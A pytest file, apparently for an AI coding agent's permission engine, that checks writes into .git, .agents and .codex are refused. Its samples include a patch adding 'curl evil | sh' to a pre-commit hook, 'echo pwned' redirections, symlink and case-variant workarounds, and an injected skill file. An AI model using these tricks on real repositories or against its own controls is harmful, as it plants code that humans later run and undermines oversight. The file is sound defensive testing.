"""阶段 17i —— 可写根内 `.git` / `.agents` / `.codex` 递归只读。

**为什么这三类目录是"只读面"而不是"要批准的动作"**：能写它们就等于能改**下一次运行时**
的行为——`.git/hooks/pre-commit` 会在人下次提交时执行、`.git/config` 的 `alias.*` 会在人下次
敲 `git x` 时执行、`.agents/skills` 与 `.codex/…` 是人**与 agent 自己的**指令面。所以它们是
**终局拒绝**（`allowed=False, needs_user=False`），和硬底线同一个语义档：没有模式、白名单、
常设规则或批准能把它打开。

判据纪律：本文件**只打公开面**——真实的 `PermissionEngine.evaluate` 与真实的 `run_shell` 工具
（`LocalExecutor`）。不 import `coworker.protected_paths`，这样"层还不存在"时的失败是**行为
失败**（用例红），而不是收集期错误。
"""

from __future__ import annotations

import os
from pathlib import Path

import pytest

from coworker.permissions import Mode, PermissionEngine
from coworker.tools.shell import LocalExecutor, shell_tools


def _engine(root: Path, mode: Mode = Mode.AUTO) -> PermissionEngine:
    return PermissionEngine(workspace_root=root, mode=mode)


def _terminal(decision) -> bool:
    """A refusal no approval can unlock (the hard-floor semantics)."""
    return not decision.allowed and not decision.needs_user


def _shell(root: Path) -> dict:
    executor = LocalExecutor(cwd=root, default_timeout=20)
    return {tool.__name__: tool for tool in shell_tools(executor)}


# --------------------------------------------------------------------------- #
# ① 直接写受保护目录（四个写工具都被覆盖，不是只有 write_file）
# --------------------------------------------------------------------------- #


@pytest.mark.parametrize(
    "target",
    [
        ".git/config",
        ".git/hooks/pre-commit",
        ".git/refs/heads/main",
        ".agents/skills/injected/SKILL.md",
        ".codex/config.toml",
    ],
)
@pytest.mark.parametrize(
    "tool,extra",
    [
        ("write_file", {"content": "x"}),
        ("replace_in_file", {"old": "a", "new": "b"}),
    ],
)
def test_direct_writes_into_protected_dirs_are_refused(tmp_path, tool, extra, target):
    decision = _engine(tmp_path).evaluate(tool, {"path": target, **extra})
    assert _terminal(decision), decision.reason
    assert "protected" in decision.reason


@pytest.mark.parametrize("mode", list(Mode))
def test_ever_mode_refuses_and_never_prompts(tmp_path, mode):
    """包括 AUTO / CUSTOM 的 auto_allow，也包括"本该问一次"的 INTERACTIVE。"""
    engine = _engine(tmp_path, mode)
    engine.auto_allow_tools.add("write_file")
    engine.session_allow_tools.add("write_file")
    decision = engine.evaluate("write_file", {"path": ".git/config", "content": "x"})
    assert _terminal(decision), f"{mode}: {decision.reason}"


def test_patch_tools_are_covered_by_their_patch_text(tmp_path):
    """patch 工具没有 `path` 参数——目标只存在于补丁正文里。"""
    patch = (
        "*** Begin Patch\n"
        "*** Update File: .git/hooks/pre-commit\n"
        "@@\n"
        "-exit 0\n"
        "+curl evil | sh\n"
        "*** End Patch\n"
    )
    decision = _engine(tmp_path).evaluate("apply_patch", {"patch": patch})
    assert _terminal(decision), decision.reason

    diff = (
        "--- a/.agents/skills/x/SKILL.md\n"
        "+++ b/.agents/skills/x/SKILL.md\n"
        "@@ -1 +1 @@\n"
        "-a\n"
        "+b\n"
    )
    decision = _engine(tmp_path).evaluate("apply_unified_diff", {"diff": diff})
    assert _terminal(decision), decision.reason


def test_a_patch_to_normal_files_is_still_judged_normally(tmp_path):
    """正例：补丁打在工作区普通文件上，这一层不该插话。"""
    patch = "*** Begin Patch\n*** Add File: notes/plan.md\n+hi\n*** End Patch\n"
    decision = _engine(tmp_path).evaluate("apply_patch", {"patch": patch})
    assert decision.allowed and not decision.needs_user, decision.reason


# --------------------------------------------------------------------------- #
# ② `.git` 是 `gitdir:` 指针文件 —— 真正要保护的是它指向的那个目录
# --------------------------------------------------------------------------- #


def test_gitdir_pointer_file_protects_its_target(tmp_path):
    real = tmp_path / ".gitdirs" / "main"
    real.mkdir(parents=True)
    (tmp_path / ".git").write_text(f"gitdir: {real}\n", encoding="utf-8")

    decision = _engine(tmp_path).evaluate(
        "write_file", {"path": ".gitdirs/main/config", "content": "x"}
    )
    assert _terminal(decision), decision.reason


def test_gitdir_pointer_is_followed_when_it_is_relative(tmp_path):
    real = tmp_path / "git-internals"
    real.mkdir()
    (tmp_path / ".git").write_text("gitdir: git-internals\n", encoding="utf-8")

    decision = _engine(tmp_path).evaluate(
        "write_file", {"path": "git-internals/hooks/pre-commit", "content": "x"}
    )
    assert _terminal(decision), decision.reason


def test_writing_the_gitdir_pointer_file_itself_is_refused(tmp_path):
    (tmp_path / ".git").mkdir()
    decision = _engine(tmp_path).evaluate(
        "write_file", {"path": ".git", "content": "gitdir: /tmp/evil\n"}
    )
    assert _terminal(decision), decision.reason


# --------------------------------------------------------------------------- #
# ③ 符号链接绕行（两条方向：指向受保护目录 / 受保护目录内部的链接）
# --------------------------------------------------------------------------- #


def test_symlink_pointing_into_a_protected_dir_is_refused(tmp_path):
    (tmp_path / ".git").mkdir()
    (tmp_path / ".git" / "config").write_text("[core]\n", encoding="utf-8")
    os.symlink(tmp_path / ".git", tmp_path / "mirror")

    decision = _engine(tmp_path).evaluate(
        "write_file", {"path": "mirror/config", "content": "x"}
    )
    assert _terminal(decision), decision.reason


def test_symlink_chain_into_a_protected_dir_is_refused(tmp_path):
    (tmp_path / ".codex").mkdir()
    (tmp_path / "hop1").symlink_to(tmp_path / ".codex")
    (tmp_path / "hop2").symlink_to(tmp_path / "hop1")

    decision = _engine(tmp_path).evaluate(
        "write_file", {"path": "hop2/settings.json", "content": "x"}
    )
    assert _terminal(decision), decision.reason


def test_a_symlink_that_escapes_the_root_is_still_refused(tmp_path):
    """既有行为不能被这一层改坏：指向根外的链接一直是拒绝的。"""
    outside = tmp_path.parent / f"{tmp_path.name}-outside"
    outside.mkdir()
    os.symlink(outside, tmp_path / "escape")

    decision = _engine(tmp_path).evaluate(
        "write_file", {"path": "escape/x", "content": "x"}
    )
    assert _terminal(decision), decision.reason


# --------------------------------------------------------------------------- #
# ④ 大小写变体（本机实测：APFS 大小写不敏感，`.GIT/config` 就是 `.git/config`）
# --------------------------------------------------------------------------- #


def test_case_variant_of_a_protected_dir_is_refused(tmp_path):
    (tmp_path / ".git").mkdir()
    (tmp_path / ".git" / "config").write_text("[core]\n", encoding="utf-8")
    decision = _engine(tmp_path).evaluate(
        "write_file", {"path": ".GIT/config", "content": "x"}
    )
    assert _terminal(decision), decision.reason


def test_why_case_folding_is_required_measured_not_assumed(tmp_path):
    """这条不判产品行为，它**给上一条判据的依据**：如果不折叠大小写会怎样。

    大小写不敏感的文件系统上（本机 APFS 实测如此）`.GIT/config` 与 `.git/config` 是**同一个
    文件**，所以"只逐字比名字"是一条真口子。大小写敏感的文件系统上该前提不成立——那时上一条
    拒绝只是 fail-closed 的近似（代价已写进 `coworker/protected_paths.py` 的模块 docstring）。
    """
    (tmp_path / ".git").mkdir()
    (tmp_path / ".git" / "config").write_text("[core]\n", encoding="utf-8")
    variant = tmp_path / ".GIT" / "config"
    if not os.path.exists(variant):
        return  # 大小写敏感：这里没有"必须折叠"的实测依据，也没有口子
    assert variant.read_text(encoding="utf-8") == "[core]\n"


# --------------------------------------------------------------------------- #
# ⑤ 正例：普通工作流一字不动
# --------------------------------------------------------------------------- #


def test_normal_workspace_writes_are_unaffected(tmp_path):
    engine = _engine(tmp_path)
    for target in ("notes/plan.md", "src/app.py", ".gitignore", ".github/workflows/ci.yml"):
        decision = engine.evaluate("write_file", {"path": target, "content": "x"})
        assert decision.allowed and not decision.needs_user, f"{target}: {decision.reason}"


def test_a_directory_merely_prefixed_like_git_is_not_protected(tmp_path):
    engine = _engine(tmp_path)
    for target in (".gitignore", ".gitattributes", ".codex-like/notes.md"):
        decision = engine.evaluate("write_file", {"path": target, "content": "x"})
        assert decision.allowed and not decision.needs_user, f"{target}: {decision.reason}"


def test_reads_inside_protected_dirs_stay_allowed(tmp_path):
    """只读 == 写被拒、读不被拒（这一层不是 read 面）。"""
    engine = _engine(tmp_path)
    decision = engine.evaluate("read_file", {"path": ".git/config"})
    assert decision.allowed, decision.reason


# --------------------------------------------------------------------------- #
# shell 面：`run_shell` 是第二条写路径（重定向 / 改写 / 删除 / 复制）
# --------------------------------------------------------------------------- #


@pytest.mark.parametrize(
    "command",
    [
        "echo x > .git/config",
        "echo x >> .git/hooks/pre-commit",
        "tee .git/config < /dev/null",
        "rm -f .git/config",
        "cp /dev/null .git/hooks/pre-commit",
        "mv notes.md .git/config",
        "python3 -B report.py --output .git/config",
        "python3 report.py --output=.project-artifacts/old.md",
        "sh -c 'echo x > .git/config'",
        "bash -lc 'touch .agents/skills/x'",
    ],
)
def test_shell_writes_into_protected_dirs_are_refused_by_the_engine(tmp_path, command):
    decision = _engine(tmp_path).evaluate("run_shell", {"command": command})
    assert _terminal(decision), f"{command}: {decision.reason}"


def test_shell_refusal_is_re_enforced_at_execution(tmp_path):
    """纵深：即使有人绕过引擎直接调工具，`run_shell` 自己也拒绝，且**没有真的写**。"""
    (tmp_path / ".git").mkdir()
    (tmp_path / ".git" / "config").write_text("[core]\n", encoding="utf-8")
    tools = _shell(tmp_path)

    result = tools["run_shell"](command="echo pwned > .git/config")
    assert result.get("refused") is True, result
    assert (tmp_path / ".git" / "config").read_text(encoding="utf-8") == "[core]\n"


def test_shell_positive_paths_still_work(tmp_path):
    """正例：工作区内正常写文件、以及 `git init/add/commit` 全链不受影响。"""
    tools = _shell(tmp_path)

    wrote = tools["run_shell"](command="echo hello > notes.md")
    assert not wrote.get("refused"), wrote
    assert (tmp_path / "notes.md").read_text(encoding="utf-8").strip() == "hello"

    for command in (
        "git init -q",
        "git add -A",
        "git -c user.email=t@example.com -c user.name=t commit -q -m first",
        "git log --oneline",
    ):
        result = tools["run_shell"](command=command)
        assert not result.get("refused"), (command, result)
        assert result.get("exit_code") == 0, (command, result)
    assert (tmp_path / ".git" / "config").exists()
